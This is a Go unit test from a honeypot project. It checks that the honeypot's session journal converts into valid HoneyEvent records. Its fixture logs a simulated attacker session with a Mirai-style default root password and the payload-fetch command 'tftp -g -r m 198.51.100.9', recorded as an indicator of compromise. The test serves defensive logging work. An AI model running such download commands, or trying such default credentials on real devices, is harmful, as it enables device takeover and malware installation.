// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package honeyevent

import (
	"bytes"
	"testing"
	"time"

	"github.com/CyberMind-FR/secubox-deb/secubox-sas-telnet/internal/journal"
)

// Compatibilité ascendante prouvée sur le VRAI écrivain du sas (journal.Journal), pas seulement sur un fichier
// d'exemple : chaque ligne qu'il produit aujourd'hui s'adapte en HoneyEvent v1 conforme.
func TestJournalReelAdapte(t *testing.T) {
	var b bytes.Buffer
	j := journal.Nouveau(&b, "20261207T080000Z-0123456789ab", 1<<20)
	j.Maint = func() time.Time { return time.Date(2026, 12, 7, 8, 0, 0, 123456789, time.UTC) }
	j.Ecrire(journal.Evenement{Type: "debut", Src: "192.0.2.10", SrcPort: 50000, Decor: "busybox-arm", Protocole: "ssh"})
	j.Ecrire(journal.Evenement{Type: "login", Utilisateur: "root\x00", MotDePasse: "vizxv", Accepte: true, Methode: "password", Client: "SSH-2.0-libssh"})
	j.Ecrire(journal.Evenement{Type: "commande", Commande: "tftp -g -r m 198.51.100.9", IoC: []journal.IoC{{Genre: "hote", Valeur: "198.51.100.9", Outil: "tftp"}}})
	j.Ecrire(journal.Evenement{Type: "refus", Motif: "subsystem", Commande: "sftp"})
	j.Ecrire(journal.Evenement{Type: "fin", Motif: "delai"})
	evs := DepuisSasJSONL(bytes.Split(bytes.TrimRight(b.Bytes(), "\n"), []byte("\n")), "gk1")
	if len(evs) != 5 {
		t.Fatalf("%d événements adaptés, 5 attendus", len(evs))
	}
	for i, ev := range evs {
		if e := Valider(ev); len(e) > 0 {
			t.Errorf("#%d : %v", i, e)
		}
	}
	if e := VerifierChaine(evs); len(e) > 0 {
		t.Fatal(e)
	}
	if evs[2]["evid"] == nil || evs[4]["evid"] != evs[2]["evid"] {
		t.Fatal("EVID du journal non repris")
	}
	if evs[1]["donnees"].(map[string]any)["utilisateur"] != `root\x00` {
		t.Fatalf("assainissement du journal non conservé : %v", evs[1]["donnees"])
	}
	if evs[0]["capteur"].(map[string]any)["nom"] != "sas-ssh" || evs[3]["donnees"].(map[string]any)["quoi"] != "subsystem" {
		t.Fatal("protocole ou refus mal adapté")
	}
}
